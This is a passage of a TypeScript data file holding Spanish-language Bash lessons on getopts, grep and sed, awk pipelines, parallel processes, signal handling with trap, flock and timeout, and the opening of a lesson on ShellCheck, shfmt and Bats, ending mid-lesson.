import type { Lesson } from "../../types";

/**
 * Template literal "crudo" para código de shell: conserva las barras invertidas tal cual
 * (`\n`, `\.`, `\t`). Solo hay que escribir `\${` para obtener `${` y `` \` `` para un backtick.
 */
const sh = (s: TemplateStringsArray): string => s.raw.join("").replace(/\\(?=\$\{|`)/g, "");

/** Bash: Scripts de verdad, Procesos y señales y En producción (lecciones 17–24). Ver docs/curriculum/bash.md */
const lessons: Lesson[] = [
  // ───────────────────────────── 17 ─────────────────────────────
  {
    slug: "bash-opciones-con-getopts",
    title: "Opciones de línea de comandos con getopts",
    summary: "Haz que tu script acepte opciones como -e staging o -n, muestre una ayuda clara y organice todo con el patrón main \"$@\".",
    skillId: "bash",
    level: "intermedio",
    minutes: 8,
    module: "Scripts de verdad",
    objective: "leer opciones cortas con `getopts`, mostrar una ayuda con `-h` y estructurar el script con `main \"$@\"`.",
    blocks: [
      {
        type: "p",
        text: "Tu script de deploy recibe el entorno como primer argumento y el modo de prueba como segundo. Un compañero lo ejecuta con los argumentos al revés y despliega en producción sin querer. Las herramientas serias no dependen del orden: usan opciones con nombre, como `-e staging -n`.",
      },
      {
        type: "term",
        term: "getopts",
        definition: "un builtin de Bash que recorre las opciones cortas de un script (`-e valor`, `-n`) una por una, para que no tengas que analizarlas a mano.",
      },
      {
        type: "callout",
        tone: "analogy",
        text: "Los argumentos posicionales son como un formulario sin etiquetas: tienes que acordarte de que el tercer casillero es el teléfono. Las opciones son campos con nombre: «entorno: staging». Se pueden llenar en cualquier orden y quien lee entiende qué es cada dato.",
      },
      { type: "h2", text: "Un script con opciones de verdad" },
      {
        type: "code",
        lang: "bash",
        code: sh`main() {
  local entorno=staging simulacion=false opt
  while getopts ':e:nh' opt; do
    case $opt in
      e) entorno=$OPTARG ;;
      n) simulacion=true ;;
      h) uso; return 0 ;;
      :) echo "falta el valor de -$OPTARG" >&2; return 2 ;;
      ?) echo "opción inválida: -$OPTARG" >&2; return 2 ;;
    esac
  done
  shift $(( OPTIND - 1 ))      # ahora $@ tiene solo los servicios
  desplegar "$entorno" "$simulacion" "$@"   # otra función hace el trabajo
}
main "$@"`,
      },
      {
        type: "list",
        items: [
          "`':e:nh'`: las letras válidas. `e:` lleva valor (queda en `OPTARG`); `n` y `h` no.",
          "Los `:` iniciales activan el modo silencioso: tú decides los mensajes de error.",
          "`shift $(( OPTIND - 1 ))` descarta las opciones ya leídas y deja los argumentos restantes.",
          "`main \"$@\"` al final: todo el flujo vive en funciones y el script se lee de arriba abajo.",
        ],
      },
      {
        type: "check",
        question: "Con la cadena `':e:nh'`, ¿qué pasa si alguien ejecuta `./deploy.sh -e` sin valor?",
        options: [
          "`entorno` queda vacío y el script sigue como si `-e` hubiera recibido un texto vacío.",
          "`getopts` deja `:` en `opt` y la letra `e` en `OPTARG`, y el script avisa que falta el valor.",
          "`getopts` toma el siguiente argumento como valor de `-e`, aunque no exista ninguno.",
        ],
        answer: 1,
        explanation: "En modo silencioso, una opción a la que le falta su valor llega como `:`, con la letra en `OPTARG`. Por eso el `case` tiene una rama `:)` que explica el problema.",
      },
      { type: "h2", text: "Una ayuda que se entienda" },
      {
        type: "code",
        lang: "bash",
        code: sh`uso() {
  cat <<EOF
Uso: \${0##*/} [-n] [-e entorno] <servicio>...
  -e  entorno de destino (por defecto: staging)
  -n  simulación: muestra lo que haría sin hacerlo
  -h  muestra esta ayuda
EOF
}`,
        caption: "`${0##*/}` es el nombre del script sin la carpeta, para que la ayuda diga `deploy.sh`.",
      },
      {
        type: "p",
        text: "La ayuda va a stdout cuando la piden con `-h` y a stderr cuando la muestras por un error. Así, `./deploy.sh -h | less` funciona, y un uso incorrecto no ensucia la salida de datos. Termina con código 0 si la pidieron y 2 si fue por mal uso.",
      },
      {
        type: "callout",
        tone: "tip",
        text: "`getopts` solo maneja opciones cortas. Si quieres `--entorno`, haz un bucle a mano: `while (( $# )); do case $1 in --entorno) entorno=$2; shift ;; ... esac; shift; done`. Evita el viejo comando `getopt` (sin s) de algunos sistemas: no maneja bien los espacios.",
      },
      {
        type: "try",
        prompt: "Agrega al script una opción `-v` (sin valor) que active un modo detallado guardando `detallado=true`. ¿Qué cambias en la cadena de `getopts` y en el `case`?",
        answer: "La cadena pasa a ser `':e:nhv'` y el `case` suma la rama `v) detallado=true ;;`. Declara `detallado=false` junto a las otras variables locales y agrega la línea `-v` en la ayuda.",
      },
      {
        type: "check",
        question: "Después del bucle de `getopts`, ¿para qué sirve `shift $(( OPTIND - 1 ))`?",
        options: [
          "Para borrar las variables de las opciones y dejar `OPTIND` en cero para la próxima vez.",
          "Para quitar de `$@` las opciones ya procesadas y quedarte solo con los argumentos restantes.",
          "Para volver a leer las opciones desde el principio, por si alguna quedó sin procesar.",
        ],
        answer: 1,
        explanation: "`OPTIND` es el número del próximo argumento por leer. Al hacer `shift` de los anteriores, `\"$@\"` queda con los servicios y `$1` es el primero de ellos.",
      },
      { type: "h2", text: "Lo que viene" },
      {
        type: "p",
        text: "Con esto tienes la estructura de un script profesional. Ahora volvemos al trabajo diario en la terminal: buscar y transformar texto en logs y archivos con `grep` y `sed`.",
      },
    ],
    keyTakeaways: [
      "Las opciones con nombre evitan errores por el orden de los argumentos.",
      "`getopts ':e:nh'`: `:` tras una letra significa que lleva valor, que queda en `OPTARG`.",
      "`shift $(( OPTIND - 1 ))` deja en `$@` solo los argumentos posicionales.",
      "Ofrece siempre `-h` y organiza el script con funciones y `main \"$@\"`.",
    ],
  },

  // ───────────────────────────── 18 ─────────────────────────────
  {
    slug: "bash-grep-y-sed",
    title: "Buscar y editar texto: grep y sed",
    summary: "Filtra líneas en logs y código con grep, y reemplaza, borra o extrae partes de archivos con sed sin abrir un editor.",
    skillId: "bash",
    level: "intermedio",
    minutes: 9,
    module: "Scripts de verdad",
    objective: "filtrar líneas con las opciones clave de `grep` y hacer sustituciones y extracciones con `sed`, incluida la edición en el lugar.",
    blocks: [
      {
        type: "p",
        text: "Producción tira errores 500 desde hace una hora. El log tiene 300.000 líneas. ¿En cuáles aparece `timeout`? ¿Qué pasó justo antes? Y una vez que lo encuentres, tienes que cambiar una línea de configuración en cinco servidores sin abrir un editor en cada uno.",
      },
      {
        type: "term",
        term: "grep",
        definition: "un programa que muestra solo las líneas de un texto que coinciden con un patrón. Es el filtro más usado de la terminal.",
      },
      {
        type: "term",
        term: "sed",
        definition: "un editor «de flujo»: recorre el texto línea por línea y aplica instrucciones como reemplazar o borrar, sin abrir el archivo en pantalla.",
      },
      {
        type: "callout",
        tone: "analogy",
        text: "`grep` es un colador: pasa solo lo que te interesa. `sed` es el «buscar y reemplazar» de tu procesador de texto, pero que puedes aplicar a mil archivos con una línea y repetir exactamente igual mañana.",
      },
      { type: "h2", text: "grep: encontrar líneas" },
      {
        type: "code",
        lang: "bash",
        code: sh`grep -n 'ERROR' app.log            # con número de línea
grep -i 'timeout' app.log          # sin distinguir mayúsculas
grep -v '^#' nginx.conf            # todo menos los comentarios
grep -E 'status=5[0-9]{2}' app.log # regex extendida: 500 a 599
grep -F '[req-42]' app.log         # texto literal: [ no es especial
grep -o 'user_id=[0-9]*' app.log   # solo la parte que coincide
grep -rn --include='*.py' 'os.system' src/   # buscar en un proyecto
grep -A2 -B1 'Traceback' app.log   # 1 línea antes y 2 después`,
      },
      {
        type: "p",
        text: "Como cualquier comando, `grep` deja un código: 0 si encontró, 1 si no, 2 si hubo un error. Con `-q` no imprime nada y solo responde con el código, ideal para un `if`. En proyectos grandes, `ripgrep` (`rg`) es más rápido, pero `grep` está en cualquier servidor.",
      },
      {
        type: "check",
        question: "Buscas en un log el texto literal `precio=$9.99`. ¿Qué opción evita que `$` y `.` se interpreten como regex?",
        options: [
          "`-i`",
          "`-F`",
          "`-v`",
        ],
        answer: 1,
        explanation: "`-F` trata el patrón como texto fijo. `-i` ignora mayúsculas y `-v` invierte el filtro. Ponlo además entre comillas simples para que la shell no toque el `$`.",
      },
      { type: "h2", text: "sed: reemplazar, borrar, extraer" },
      {
        type: "code",
        lang: "bash",
        code: sh`sed 's/http:/https:/g' urls.txt                # reemplaza en todas las líneas
sed -E 's/([0-9]{4})-([0-9]{2})-([0-9]{2})/\3\/\2\/\1/' f.txt  # 2026-12-15 → 15/12/2026
sed -n '10,20p' archivo.txt                    # solo las líneas 10 a 20
sed '/^#/d; /^$/d' config.ini                  # borra comentarios y vacías
sed -n '/BEGIN CERT/,/END CERT/p' bundle.pem   # entre dos marcas
sed -i.bak 's/^PermitRootLogin .*/PermitRootLogin no/' sshd_config`,
        caption: "`s/buscar/reemplazo/g`: la `g` cambia todas las apariciones de cada línea, no solo la primera.",
      },
      {
        type: "list",
        items: [
          "En el reemplazo, `\\1`, `\\2`… son los grupos entre paréntesis, y `&` es todo lo encontrado.",
          "Si el patrón tiene barras, cambia el separador: `s|/usr/local|/opt|`.",
          "`-n` con `p` imprime solo las líneas elegidas; `d` borra líneas.",
          "`-i` edita el archivo en el lugar. Con `-i.bak` guarda una copia del original.",
        ],
      },
      {
        type: "callout",
        tone: "warning",
        text: "Prueba siempre sin `-i` primero: mira la salida en pantalla y, cuando sea correcta, agrega `-i.bak`. Y ojo en macOS: su `sed` exige un argumento después de `-i` (`sed -i '' 's/a/b/' f`), así que un mismo script puede comportarse distinto en tu Mac y en el servidor Linux.",
      },
      {
        type: "try",
        prompt: "Tienes un `.env` con la línea `DEBUG=true`. Escribe el comando `sed` que la cambie a `DEBUG=false` en el archivo, guardando una copia `.env.bak`.",
        answer: "`sed -i.bak 's/^DEBUG=true$/DEBUG=false/' .env`. El `^` y el `$` aseguran que solo cambie la línea exacta y no, por ejemplo, `OTRO_DEBUG=true`. Antes de usar `-i`, prueba sin él para ver el resultado.",
      },
      {
        type: "check",
        question: "Quieres ver solo las líneas de `app.log` que tienen `ERROR` pero no `healthcheck`. ¿Qué pipeline usas?",
        options: [
          "`grep ERROR app.log | grep -v healthcheck`",
          "`grep -v ERROR app.log | grep healthcheck`",
          "`sed 's/healthcheck//' app.log | grep ERROR`",
        ],
        answer: 0,
        explanation: "Primero filtras las líneas con `ERROR` y después quitas las que mencionan `healthcheck`. La opción con `sed` borraría la palabra pero dejaría pasar esas líneas.",
      },
      { type: "h2", text: "Lo que viene" },
      {
        type: "p",
        text: "`grep` y `sed` trabajan con líneas. Cuando necesitas columnas, sumas o promedios (latencia por endpoint, ventas por cliente), la herramienta es `awk`, junto a `sort`, `uniq` y compañía.",
      },
    ],
    keyTakeaways: [
      "`grep` filtra líneas: `-i`, `-v`, `-E`, `-F`, `-o`, `-r` y `-A`/`-B` cubren casi todo.",
      "`grep -q` responde solo con el código de salida, ideal para condiciones.",
      "`sed 's/a/b/g'` reemplaza, `-n 'Np'` extrae, `'/patrón/d'` borra líneas.",
      "Prueba `sed` sin `-i` y edita después con `-i.bak`; en macOS, `-i` necesita argumento.",
    ],
  },

  // ───────────────────────────── 19 ─────────────────────────────
  {
    slug: "bash-awk-y-pipelines-de-texto",
    title: "awk y pipelines de texto: de logs a respuestas",
    summary: "Trabaja con columnas, sumas y promedios en awk, y combina sort, uniq, cut y tr para convertir logs y CSV en respuestas.",
    skillId: "bash",
    level: "intermedio",
    minutes: 10,
    module: "Scripts de verdad",
    objective: "calcular totales y promedios por grupo con `awk` y ordenar resultados por columnas con `sort` para responder preguntas sobre logs y CSV.",
    blocks: [
      {
        type: "p",
        text: "Te piden un resumen rápido: ¿cuál es la latencia promedio de cada endpoint de la API? ¿Cuánto vendió cada sucursal según este CSV? Son preguntas de «agrupar y calcular», como una tabla dinámica de una planilla. En la terminal, eso es trabajo para `awk`.",
      },
      {
        type: "term",
        term: "awk",
        definition: "un pequeño lenguaje para procesar texto por columnas: lee cada línea, la separa en campos (`$1`, `$2`…) y ejecuta las reglas que escribas.",
      },
      {
        type: "term",
        term: "Campo",
        definition: "cada columna de una línea. Por defecto awk separa por espacios; con `-F,` separa por comas, como en un CSV.",
      },
      {
        type: "callout",
        tone: "analogy",
        text: "Piensa en `awk` como una planilla que se arma sola: cada línea es una fila, cada campo una celda, y tú escribes la fórmula («si la columna 9 es mayor a 499, suma uno»). Al final, el bloque `END` es la fila de totales.",
      },
      { type: "h2", text: "Reglas: patrón { acción }" },
      {
        type: "code",
        lang: "bash",
        code: sh`# Formato del log: IP - - [fecha] "GET /ruta HTTP/1.1" status bytes segundos
awk '$9 >= 500 { n++ } END { print n + 0, "errores 5xx" }' access.log

# Latencia promedio por ruta (campo 7) usando el último campo ($NF)
awk '{ suma[$7] += $NF; cuenta[$7]++ }
     END { for (r in suma) printf "%-25s %8.3f\n", r, suma[r] / cuenta[r] }' access.log

# CSV: total por cliente, saltando la cabecera (NR > 1)
awk -F, 'NR > 1 { total[$2] += $4 } END { for (c in total) print c, total[c] }' ventas.csv`,
      },
      {
        type: "list",
        items: [
          "`$0` es la línea entera, `NF` la cantidad de campos y `$NF` el último.",
          "`NR` es el número de línea: `NR > 1` salta la cabecera.",
          "`suma[$7] += x` usa un array asociativo para agrupar por el valor del campo 7.",
          "awk sí maneja decimales, a diferencia de Bash: `printf \"%.1f\"` redondea a un decimal.",
        ],
      },
      {
        type: "check",
        question: "En un CSV `fecha,sucursal,monto`, ¿qué programa de awk suma el monto por sucursal?",
        options: [
          "`awk -F, 'NR > 1 { total[$1] += $3 } END { for (s in total) print s, total[s] }'`",
          "`awk -F, 'NR > 1 { total[$2] += $3 } END { for (s in total) print s, total[s] }'`",
          "`awk '{ total += $3 } END { print total }'`",
        ],
        answer: 1,
        explanation: "La sucursal es el campo 2 y el monto el 3, separados por comas, y hay que saltar la cabecera. La primera agrupa por fecha y la tercera no separa por comas ni agrupa.",
      },
      { type: "h2", text: "Las piezas que acompañan" },
      {
        type: "compare",
        caption: "Herramientas pequeñas que se combinan con awk",
        columns: ["Qué hace", "Ejemplo"],
        rows: [
          { label: "`sort`", values: ["Ordena: `-n` numérico, `-r` inverso, `-k` por columna", "`sort -k2,2nr`: por la columna 2, de mayor a menor"] },
          { label: "`uniq -c`", values: ["Cuenta líneas iguales consecutivas", "Siempre después de `sort`"] },
          { label: "`cut`", values: ["Saca columnas con un separador simple", "`cut -d: -f1 /etc/passwd`"] },
          { label: "`tr`", values: ["Traduce o borra caracteres", "`tr '[:upper:]' '[:lower:]'`"] },
          { label: "`jq`", values: ["Lee y filtra JSON", "`jq -r '.items[].name'`"] },
        ],
      },
      {
        type: "code",
        lang: "bash",
        code: sh`# Las 10 palabras más frecuentes de un texto
tr -cs '[:alpha:]' '\n' < libro.txt | tr '[:upper:]' '[:lower:]' |
  sort | uniq -c | sort -k1,1nr -k2,2 | head -n 10

# Pasar un valor de la shell a awk de forma segura
awk -v umbral="$UMBRAL" '$3 > umbral' metricas.txt`,
        caption: "`sort -k1,1nr -k2,2`: por cantidad de mayor a menor y, en empate, alfabético.",
      },
      {
        type: "callout",
        tone: "warning",
        text: "Nunca metas una variable de la shell dentro del programa de awk, como `awk \"\\$3 > $x\"`: es frágil y permite inyectar código. Usa `-v nombre=valor`. Y para CSV con comas dentro de comillas, awk no alcanza: usa una herramienta de CSV o Python.",
      },
      {
        type: "p",
        text: "Dos detalles que evitan sorpresas: ordena con `LC_ALL=C sort` para que el orden sea el mismo en cualquier máquina (el idioma del sistema cambia cómo se ordenan las letras), y para JSON usa siempre `jq`: buscar campos de JSON con `grep` funciona hasta que el formato cambia.",
      },
      {
        type: "try",
        prompt: "Tienes `latencias.csv` con cabecera `servicio,ms`. Escribe un comando que imprima cada servicio con su promedio de ms con un decimal, ordenado alfabéticamente.",
        answer: "`awk -F, 'NR > 1 { s[$1] += $2; n[$1]++ } END { for (k in s) printf \"%s %.1f\\n\", k, s[k] / n[k] }' latencias.csv | LC_ALL=C sort`. El `for (k in s)` de awk no tiene orden fijo, por eso se ordena después con `sort`.",
      },
      {
        type: "check",
        question: "Ejecutas el mismo `sort` en tu laptop y en el servidor de CI y los resultados salen en distinto orden. ¿Qué es lo más probable?",
        options: [
          "Uno de los dos `sort` está roto o es de una versión vieja que ordena mal los acentos.",
          "La configuración de idioma (locale) es distinta; con `LC_ALL=C sort` ordenan igual.",
          "`sort` ordena al azar las líneas repetidas, así que cada ejecución sale distinta.",
        ],
        answer: 1,
        explanation: "El locale define cómo se comparan las letras, acentos y mayúsculas. Fijar `LC_ALL=C` hace el orden reproducible (y además más rápido).",
      },
      { type: "h2", text: "Lo que viene" },
      {
        type: "p",
        text: "Ya resuelves preguntas sobre texto. Ahora pasamos a otro superpoder de los scripts: lanzar varias tareas a la vez, esperar a que terminen y enterarte de cuál falló.",
      },
    ],
    keyTakeaways: [
      "awk procesa por campos: `$1`…`$NF`, `NR` y `-F` para el separador.",
      "Los arrays de awk (`suma[$2] += $3`) agrupan y el bloque `END` imprime los totales.",
      "`sort -k`, `uniq -c`, `cut` y `tr` completan el análisis; `jq` es para JSON.",
      "Pasa valores con `awk -v` y ordena con `LC_ALL=C` para resultados reproducibles.",
    ],
    practice: ["bash-palabras-mas-frecuentes", "bash-resumen-latencias-awk"],
  },

  // ───────────────────────────── 20 ─────────────────────────────
  {
    slug: "bash-procesos-en-segundo-plano",
    title: "Procesos en segundo plano y trabajo en paralelo",
    summary: "Lanza tareas en paralelo con &, espera cada una con wait para saber cuál falló y limita cuántas corren a la vez con wait -n o xargs -P.",
    skillId: "bash",
    level: "avanzado",
    minutes: 9,
    module: "Procesos y señales",
    objective: "lanzar tareas en segundo plano, esperar a cada una para propagar sus fallos y limitar la concurrencia con `wait -n` o `xargs -P`.",
    blocks: [
      {
        type: "p",
        text: "Tu script despliega en tres regiones, una después de otra, y cada una tarda cuatro minutos: doce minutos en total. Las tres son independientes. Si las lanzas a la vez, terminas en cuatro. El problema es enterarte si alguna falló.",
      },
      {
        type: "term",
        term: "Proceso",
        definition: "un programa en ejecución. Cada uno tiene un número único, el PID, que sirve para esperarlo o detenerlo.",
      },
      {
        type: "term",
        term: "Segundo plano",
        definition: "un proceso que lanzas con `&` al final: el script sigue con la línea siguiente sin esperar a que termine.",
      },
      {
        type: "callout",
        tone: "analogy",
        text: "Es como cocinar: pones el arroz, y mientras se hace cortas la verdura y calientas la sartén. No te quedas mirando la olla. Pero antes de servir, revisas que cada cosa haya salido bien: ese «revisar cada olla» es `wait`.",
      },
      { type: "h2", text: "&, $! y wait" },
      {
        type: "code",
        lang: "bash",
        code: sh`pids=()
for region in us-east-1 eu-west-1 sa-east-1; do
  ./desplegar.sh "$region" > "logs/$region.log" 2>&1 &
  pids+=( "$!" )                 # $! es el PID del último proceso lanzado con &
done

fallos=0
for pid in "\${pids[@]}"; do
  wait "$pid" || fallos=$(( fallos + 1 ))   # wait PID devuelve su código
done
(( fallos == 0 )) || { echo "$fallos despliegues fallaron" >&2; exit 1; }`,
        caption: "Cada región escribe en su propio log para que las salidas no se mezclen.",
      },
      {
        type: "p",
        text: "La clave está en esperar cada PID por separado. `wait` sin argumentos espera a todos, pero no te dice si alguno falló. `wait \"$pid\"` devuelve exactamente el código de salida de ese proceso, y así puedes contar los fallos.",
      },
      {
        type: "diagram",
        caption: "Las tres tareas corren a la vez; el script espera a cada una y recién entonces decide si todo salió bien.",
        layout: "flow",
        nodes: [
          { label: "Lanzar con &", sub: "3 procesos en paralelo" },
          { label: "Guardar $!", sub: "un PID por tarea" },
          { label: "wait PID", sub: "código de cada una", highlight: true },
          { label: "Decidir", sub: "exit 1 si alguna falló" },
        ],
      },
      {
        type: "check",
        question: "Lanzaste tres tareas con `&` y al final pusiste solo `wait`. Una de ellas falló. ¿Qué código tiene tu script?",
        options: [
          "El de la tarea que falló, porque `wait` devuelve el peor código de todas.",
          "0: `wait` sin argumentos espera a todas pero no devuelve sus códigos.",
          "El script se detiene apenas falla la tarea, aunque sigan corriendo las otras dos.",
        ],
        answer: 1,
        explanation: "`wait` a secas devuelve 0 cuando terminan todas. Para propagar fallos tienes que guardar cada PID y esperarlos uno por uno.",
      },
      { type: "h2", text: "No lanzar mil a la vez" },
      {
        type: "p",
        text: "Si tienes 500 imágenes para convertir, lanzar 500 procesos a la vez satura la máquina. Lo razonable es tener, por ejemplo, cuatro trabajando y lanzar uno nuevo cuando termina otro.",
      },
      {
        type: "code",
        lang: "bash",
        code: sh`max=4
for img in fotos/*.jpg; do
  # jobs -rp lista los PID que siguen corriendo; si hay 4, espera a que termine uno
  while (( $(jobs -rp | wc -l) >= max )); do wait -n; done
  convert "$img" -resize 800x "miniaturas/\${img##*/}" &
done
wait

# Lo mismo con xargs: -0 tolera cualquier nombre, -P 4 en paralelo
find fotos -name '*.jpg' -print0 | xargs -0 -P 4 -I{} convert {} -resize 800x miniaturas/`,
        caption: "`convert` (de ImageMagick) achica cada foto. `wait -n` espera a que termine cualquiera de las tareas en curso (Bash 4.3 o más).",
      },
      {
        type: "callout",
        tone: "warning",
        text: "Si varias tareas en paralelo escriben en el mismo archivo o la misma terminal, las líneas se mezclan y el log se vuelve ilegible. Dale a cada tarea su propio archivo de salida, como en el ejemplo de las regiones.",
      },
      {
        type: "try",
        prompt: "Escribe un script que lance `sleep 2` y `sleep 3` en segundo plano y después los espere. Mídelo con `time ./script.sh`. ¿Tarda 5 segundos o 3? ¿Por qué?",
        answer: "Tarda unos 3 segundos: los dos `sleep` corren a la vez, así que el total es el de la tarea más larga, no la suma. Si quitas los `&`, tarda 5.",
      },
      {
        type: "check",
        question: "Debes procesar 2.000 archivos con un comando que usa mucha CPU, en una máquina de 4 núcleos. ¿Cuál es el enfoque más sensato?",
        options: [
          "Lanzar los 2.000 con `&` y un `wait` final, para que el sistema reparta la carga.",
          "Procesarlos de a uno, sin paralelismo, para no arriesgar que la máquina se trabe.",
          "Usar `xargs -0 -P 4` (o `wait -n`) para tener unos 4 trabajando a la vez.",
        ],
        answer: 2,
        explanation: "Limitar la concurrencia a la cantidad de núcleos aprovecha la máquina sin saturarla. 2.000 procesos a la vez compiten por la CPU y la memoria; de a uno desperdicias tres núcleos.",
      },
      { type: "h2", text: "Lo que viene" },
      {
        type: "p",
        text: "Cuando lanzas procesos, también tienes que saber detenerlos bien. ¿Qué pasa si alguien presiona Ctrl+C a la mitad, o si Docker detiene tu contenedor? Eso son las señales, y la herramienta para manejarlas es `trap`.",
      },
    ],
    keyTakeaways: [
      "`&` lanza en segundo plano y `$!` da el PID del último proceso lanzado.",
      "`wait PID` devuelve el código de ese proceso; `wait` a secas no informa fallos.",
      "Limita la concurrencia con `wait -n` o `xargs -P`.",
      "Cada tarea en paralelo debe escribir en su propio archivo de log.",
    ],
  },

  // ───────────────────────────── 21 ─────────────────────────────
  {
    slug: "bash-senales-trap-y-limpieza",
    title: "Señales y trap: limpiar siempre, pase lo que pase",
    summary: "Entiende SIGINT, SIGTERM y SIGKILL, limpia temporales con trap EXIT, evita ejecuciones dobles con flock y pon límites de tiempo con timeout.",
    skillId: "bash",
    level: "avanzado",
    minutes: 9,
    module: "Procesos y señales",
    objective: "registrar una limpieza con `trap ... EXIT`, responder a Ctrl+C y SIGTERM, y usar `timeout`, `flock` y `exec` en scripts que corren solos.",
    blocks: [
      {
        type: "p",
        text: "Tu script de respaldo crea una carpeta temporal con 5 GB y abre un túnel a la base de datos. Alguien presiona Ctrl+C a la mitad. El script muere, pero la carpeta queda ocupando disco y el túnel sigue abierto. Repite eso unas semanas y el servidor se llena.",
      },
      {
        type: "term",
        term: "Señal",
        definition: "un aviso que el sistema le manda a un proceso, como «interrumpe» (Ctrl+C) o «termina, por favor». El proceso puede reaccionar a la mayoría.",
      },
      {
        type: "term",
        term: "trap",
        definition: "el builtin que registra qué comandos ejecutar cuando llega una señal o cuando el script termina.",
      },
      {
        type: "callout",
        tone: "analogy",
        text: "Es la regla del campamento: «deja el lugar como lo encontraste». No importa si te vas porque terminaste, porque llovió o porque te llamaron de urgencia: antes de irte, juntas la basura. `trap ... EXIT` es esa regla escrita en tu script.",
      },
      { type: "h2", text: "Las señales que importan" },
      {
        type: "compare",
        caption: "Señales frecuentes y cómo reaccionar",
        columns: ["Quién la manda", "¿Se puede atrapar?"],
        rows: [
          { label: "SIGINT (2)", values: ["Ctrl+C en la terminal", "Sí: sal con código 130"] },
          { label: "SIGTERM (15)", values: ["`kill`, systemd, Docker y Kubernetes al detener", "Sí: sal con código 143"] },
          { label: "SIGKILL (9)", values: ["`kill -9` o el sistema sin memoria", "No: el proceso muere sin poder limpiar"] },
          { label: "EXIT", values: ["Bash, al terminar el script por cualquier motivo", "Sí: es el lugar ideal para limpiar"] },
        ],
      },
      { type: "h2", text: "Limpiar con trap EXIT" },
      {
        type: "code",
        lang: "bash",
        code: sh`#!/usr/bin/env bash
set -euo pipefail
tmpdir="$(mktemp -d)"
pid_tunel=""

limpiar() {
  [[ -n $pid_tunel ]] && kill "$pid_tunel" 2>/dev/null || true
  rm -rf -- "$tmpdir"
}
trap limpiar EXIT
trap 'echo "interrumpido" >&2; exit 130' INT
trap 'echo "detenido por SIGTERM" >&2; exit 143' TERM

ssh -N -L 5433:db.interna:5432 bastion & pid_tunel=$!
pg_dump -h localhost -p 5433 app > "$tmpdir/dump.sql"`,
        caption: "El `exit` dentro de los traps de INT y TERM dispara después el trap de EXIT, que limpia.",
      },
      {
        type: "check",
        question: "Tu script tiene `trap limpiar EXIT` y `set -e`. Un comando falla en la mitad. ¿Se ejecuta `limpiar`?",
        options: [
          "No: `set -e` corta el script en seco, sin ejecutar ninguna línea ni trap más.",
          "Sí: EXIT se dispara cada vez que el script termina, también por un error.",
          "Solo si el error fue por `Ctrl+C`, porque EXIT es la señal de interrupción.",
        ],
        answer: 1,
        explanation: "Esa es la gracia de EXIT: corre al terminar por cualquier motivo, salvo SIGKILL, que no da oportunidad de reaccionar a nadie.",
      },
      { type: "h2", text: "Scripts que corren solos: timeout, flock y exec" },
      {
        type: "code",
        lang: "bash",
        code: sh`timeout 30s curl -fsS "$URL"          # lo corta a los 30 s (código 124)
timeout -k 5s 60s ./migracion.sh      # SIGTERM a los 60 s, SIGKILL 5 s después

exec 9> /var/lock/backup.lock         # evitar dos backups a la vez (cron)
flock -n 9 || { echo "ya hay un backup en curso" >&2; exit 0; }

exec gunicorn app:app --bind 0.0.0.0:8000   # última línea de un entrypoint de Docker`,
      },
      {
        type: "list",
        items: [
          "`timeout` evita que un comando colgado bloquee tu script, o tu pipeline de CI, para siempre.",
          "`flock` toma un candado sobre un archivo; si otro proceso ya lo tiene, `-n` falla al instante. Se libera solo cuando el proceso termina.",
          "`exec comando` reemplaza la shell por el comando: hereda el PID y recibe las señales directamente.",
        ],
      },
      {
        type: "callout",
        tone: "warning",
        text: "En un contenedor, el proceso principal es el PID 1, y el sistema no le aplica la acción por defecto de SIGTERM. Si tu `entrypoint.sh` no tiene un `trap` ni termina con `exec`, `docker stop` espera el plazo (10 segundos por defecto) y lo mata con SIGKILL, sin limpieza. Termina el entrypoint con `exec`.",
      },
      {
        type: "try",
        prompt: "Escribe un script que cree un archivo con `mktemp`, registre `trap 'rm -f \"$tmp\"; echo limpio' EXIT` y haga `sleep 30`. Ejecútalo y presiona Ctrl+C. ¿Qué ves? ¿Existe todavía el archivo?",
        answer: "Al presionar Ctrl+C el script termina y se imprime «limpio»: el trap de EXIT se ejecutó. El archivo temporal ya no existe. Si lo matas con `kill -9` desde otra terminal, no verás «limpio» y el archivo quedará.",
      },
      {
        type: "check",
        question: "Un cron ejecuta un respaldo cada 5 minutos y a veces tarda 8, así que se pisan dos ejecuciones. ¿Qué solución es más robusta?",
        options: [
          "Crear un archivo `/tmp/corriendo` al empezar y borrarlo al final.",
          "Usar `flock -n` sobre un archivo de candado al inicio del script.",
          "Agregar `sleep 3` al principio.",
        ],
        answer: 1,
        explanation: "Con un archivo marcador, si el script muere de golpe el archivo queda y bloquea para siempre. El candado de `flock` lo libera el sistema cuando el proceso termina, de cualquier forma.",
      },
      { type: "h2", text: "Lo que viene" },
      {
        type: "p",
        text: "Ya escribes scripts que se comportan bien. El último módulo es cómo se trabaja con ellos en un equipo real: herramientas que detectan errores antes de que lleguen a producción, y tests.",
      },
    ],
    keyTakeaways: [
      "SIGINT es Ctrl+C, SIGTERM es «termina, por favor» y SIGKILL no se puede atrapar.",
      "Registra la limpieza en `trap ... EXIT`: corre al terminar por cualquier motivo.",
      "En INT y TERM, sal con 130 y 143 para que quien te llamó sepa qué pasó.",
      "`timeout` pone límites, `flock` evita ejecuciones dobles y `exec` cede el PID en entrypoints.",
    ],
  },

  // ───────────────────────────── 22 ─────────────────────────────
  {
    slug: "bash-shellcheck-shfmt-y-bats",
    title: "Calidad: ShellCheck, shfmt y tests con Bats",
    summary: "Detecta bugs con ShellCheck antes de ejecutar, unifica el formato con shfmt y escribe tests con Bats para que tus scripts no se rompan al cambiar.",
    skillId: "bash",
    level: "avanzado",
    minutes: 9,
    module: "En producción",
    objective: "correr ShellCheck y shfmt sobre tus scripts, entender sus avisos y escribir un test con Bats que verifique la salida y el código de salida.",
    blocks: [
      {
        type: "p",
        text: "En tu equipo hay 40 scripts de deploy y mantenimiento. Alguien cambia uno para agregar una opción y, sin darse cuenta, saca unas comillas. Nadie lo nota hasta que un archivo con espacio en el nombre rompe el deploy del viernes. Los scripts son código de producción y merecen las mismas protecciones.",
      },
      {
        type: "term",
        term: "Análisis estático",
        definition: "revisar el código sin ejecutarlo, buscando patrones que suelen ser errores. Es como un corrector ortográfico para programas.",
      },
      {
        type: "term",
        term: "ShellCheck",
        definition: "la herramienta estándar de análisis estático para Bash. Marca variables sin comillas, `cd` sin revisar y cientos de errores más, cada uno con un código.",
      },
      {
        type: "callout",
        tone: "analogy",
        text: "ShellCheck es el colega con experiencia que lee tu script por arriba del hombro y te dice «ojo, acá falta una comilla». shfmt es el que acomoda la sangría para que todos los scripts del equipo se vean iguales. Y los tests son el ensayo general antes del estreno.",
